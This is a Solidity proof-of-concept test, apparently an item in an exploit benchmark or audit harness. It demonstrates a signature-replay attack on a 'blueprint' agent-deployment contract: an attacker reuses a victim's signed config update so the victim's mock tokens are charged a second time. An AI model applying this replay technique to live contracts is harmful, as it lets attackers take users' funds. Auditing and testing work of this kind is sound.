// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_11_L00_r1 is ExhibitHarness {
    uint256 constant COST = 100e18;
    string constant UPDATED = "updatedConfig";
    string constant SERVER = "app.crestal.network";

    address victim;
    address attacker;
    bytes32 projId;
    bytes32 reqId;

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _createDeployment();
        _victimFirstUpdate();
        _attackerReplay();
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private {
        projId = keccak256("replay-project");
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(projId, "proposal", address(0), "url", address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projId, reqId);
    }

    function _victimFirstUpdate() private {
        (bytes memory sig,) = generateSignature(projId, UPDATED, SERVER);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, UPDATED, sig);
    }

    function _attackerReplay() private {
        (bytes memory sig,) = generateSignature(projId, UPDATED, SERVER);
        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, UPDATED, sig);

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, COST, "replay did not charge victim");
    }
}
